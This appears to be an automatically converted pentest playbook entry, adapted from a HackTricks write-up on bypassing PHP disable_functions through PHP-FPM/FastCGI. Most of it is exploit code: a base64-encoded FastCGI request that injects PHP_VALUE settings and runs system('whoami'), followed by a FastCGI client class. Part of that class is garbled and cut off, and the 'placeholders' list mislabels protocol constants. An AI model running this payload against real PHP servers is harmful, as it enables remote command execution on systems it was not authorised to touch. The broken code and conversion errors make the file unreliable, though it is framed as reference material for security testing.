---
id: challenge-disable-functions-bypass-php-fpm-fastcgi-fbb699
name: disable\ functions bypass - php-fpm/FastCGI
description: PHP-FPM is presented as a superior alternative to the standard PHP FastCGI, offering features that are particularly beneficial for websites with high traffic. It operates through a master process that oversees a collection of worker processes. For a PHP script request, it's the web server that initiates a FastCGI proxy connection to the PHP-FPM service. This service has the capability to receive requests either via network ports on the server or Unix sockets. Despite the intermediary role of the proxy connection, PHP-FPM needs to be operational on the same machine as the web server. The connec
category: web
triggers: [disable functions bypass - php-fpm fastcgi, path_traversal, unknown, disable, functions, bypass, php-fpm, fastcgi]
tools: [file, cyberchef, docker, responder]
artifacts: []
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: shishirsub10-hacktricks-76446bd0f43f
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# disable\ functions bypass - php-fpm/FastCGI

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `shishirsub10-hacktricks-76446bd0f43f.json` (`TECH-EB32A43117140C26`)
**Source validation:** `imported`

## When to use

- disable\ functions bypass - php-fpm/FastCGI
- path_traversal
- Unknown

## Steps

### 1. Via Gopherus

{% hint style="danger" %} I'm not sure if this is working in modern versions because I tried once and it didn't execute anything. Please, if you have more information about this contact me via \[PEASS & HackTricks telegram group here]\(https://t.me/peass), or twitter \[@carlospolopm]\(https://twitter.com/hacktricks\_live). {% endhint %} Using Gopherus you can generate a payload to send to the FastCGI listener and execute arbitrary commands: Then, you can grab the urlencoded payload and decode it

```bash
<?php
$fp = fsockopen("unix:///var/run/php/php7.0-fpm.sock", -1, $errno, $errstr, 30); fwrite($fp,base64_decode("AQEAAQAIAAAAAQAAAAAAAAEEAAEBBAQADxBTRVJWRVJfU09GVFdBUkVnbyAvIGZjZ2ljbGllbnQgCwlSRU1PVEVfQUREUjEyNy4wLjAuMQ8IU0VSVkVSX1BST1RPQ09MSFRUUC8xLjEOAkNPTlRFTlRfTEVOR1RINzYOBFJFUVVFU1RfTUVUSE9EUE9TVAlLUEhQX1ZBTFVFYWxsb3dfdXJsX2luY2x1ZGUgPSBPbgpkaXNhYmxlX2Z1bmN0aW9ucyA9IAphdXRvX3ByZXBlbmRfZmlsZSA9IHBocDovL2lucHV0DxdTQ1JJUFRfRklMRU5BTUUvdmFyL3d3dy9odG1sL2luZGV4LnBocA0BRE9DVU1FTlRfUk9PVC8AAAAAAQQAAQAAAAABBQABAEwEADw/cGhwIHN5c3RlbSgnd2hvYW1pID4gL3RtcC93aG9hbWkudHh0Jyk7ZGllKCctLS0tLU1hZGUtYnktU3B5RDNyLS0tLS0KJyk7Pz4AAAAA"));
```

### 2. PHP exploit

{% hint style="danger" %} I'm not sure if this is working in modern versions because I tried once and I couldn't execute anything. Actually I managed to see that phpinfo() from FastCGI execution indicated that disable_functions was empty, but PHP (somehow) was still preventing me from executing any previously disabled function. Please, if you have more information about this contact me via \[PEASS & HackTricks telegram group here]\(https://t.me/peass), or twitter \[@carlospolopm]\(https://twitte

```bash
* @version     1.0
 */
class FCGIClient
{
    const VERSION_1            = 1;
    const BEGIN_REQUEST        = 1;
    const ABORT_REQUEST        = 2;
    const END_REQUEST          = 3;
    const PARAMS               = 4;
    const STDIN                = 5;
    const STDOUT               = 6;
    const STDERR               = 7;
    const DATA                 = 8;
    const GET_VALUES           = 9;
    const GET_VALUES_RESULT    = 10;
    const UNKNOWN_TYPE         = 11;
    const MAXTYPE              = self::UNKNOWN_TYPE;
    const RESPONDER            = 1;
    const AUTHORIZER           = 2;
    const FILTER               = 3;
    const REQUEST_COMPLETE     = 0;
    const CANT_MPX_CONN        = 1;
    const OVERLOADED           = 2;
    const UNKNOWN_ROLE         = 3;
    const MAX_CONNS            = 'MAX_CONNS';
    const MAX_REQS             = 'MAX_REQS';
    const MPXS_CONNS           = 'MPXS_CONNS';
    const HEADER_LEN           = 8;
    /**
     * Socket
     * @var Resource
     */
    private $_sock = null;
    /**
     * Host
     * @var String
     */
    private $_host = null;
    /**
     * Port
     * @var Integer
     */
    private $_port = null;
    /**
     * Keep Alive
     * @var Boolean
     */
    private $_keepAlive = false;
    /**
     * Constructor
     *
     * @param String $host Host of the FastCGI application
     * @param Integer $port Port of the FastCGI application
     */
    public function __construct($host, $port = 9000) // and default value for port, just for unixdomain socket
    {
        $this->_host = $host;
        $this->_port = $port;
    }
    /**
     * Define whether or not the FastCGI application should keep the connection
     * alive at the end of a request
     *
     * @param Boolean $b true if the connection should stay alive, false otherwise
     */
    public function setKeepAlive($b)
    {
        $this->_keepAlive = (boolean)$b;
        if (!$this->_keepAlive && $this->_sock) {
            fclose($this->_sock);
        }
    }
    /**
     * Get the keep alive status
     *
     * @return Boolean true if the connection should stay alive, false otherwise
     */
    public function getKeepAlive()
    {
        return $this->_keepAlive;
    }
    /**
     * Create a connection to the FastCGI application
     */
    private function connect()
    {
        if (!$this->_sock) {
            //$this->_sock = fsockopen($this->_host, $this->_port, $errno, $errstr, 5);
            $this->_sock = stream_socket_client($this->_host, $errno, $errstr, 5);
            if (!$this->_sock) {
                throw new Exception('Unable to connect to FastCGI application');
            }
        }
    }
    /**
     * Build a FastCGI packet
     *
     * @param Integer $type Type of the packet
     * @param String $content Content of the packet
     * @param Integer $requestId RequestId
     */
    private function buildPacket($type, $content, $requestId = 1)
    {
        $clen = strlen($content);
        return chr(self::VERSION_1)         /* version */
            . chr($type)                    /* type */
            . chr(($requestId >> 8) & 0xFF) /* requestIdB1 */
            . chr($requestId & 0xFF)        /* requestIdB0 */
            . chr(($clen >> 8 ) & 0xFF)     /* contentLengthB1 */
            . chr($clen & 0xFF)             /* contentLengthB0 */
            . chr(0)                        /* paddingLength */
            . chr(0)                        /* reserved */
            . $content;                     /* content */
    }
    /**
     * Build an FastCGI Name value pair
     *
     * @param String $name Name
     * @param String $value Value
     * @return String FastCGI Name value pair
     */
    private function buildNvpair($name, $value)
    {
        $nlen = strlen($name);
        $vlen = strlen($value);
        if ($nlen > 24) | 0x80) . chr(($nlen >> 16) & 0xFF) . chr(($nlen >> 8) & 0xFF) . chr($nlen & 0xFF);
        }
        if ($vlen < 128) {
            /* valueLengthB0 */
            $nvpair .= chr($vlen);
```

**Expected:** shows a disable_functions empty: So, I think that you can only set disable_functions via php .

## Placeholders to review

`VERSION_1`, `BEGIN_REQUEST`, `ABORT_REQUEST`, `END_REQUEST`, `PARAMS`, `STDIN`, `STDOUT`, `STDERR`, `DATA`, `GET_VALUES`, `GET_VALUES_RESULT`, `UNKNOWN_TYPE`, `MAXTYPE`, `RESPONDER`, `AUTHORIZER`, `FILTER`, `REQUEST_COMPLETE`, `CANT_MPX_CONN`, `OVERLOADED`, `UNKNOWN_ROLE`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
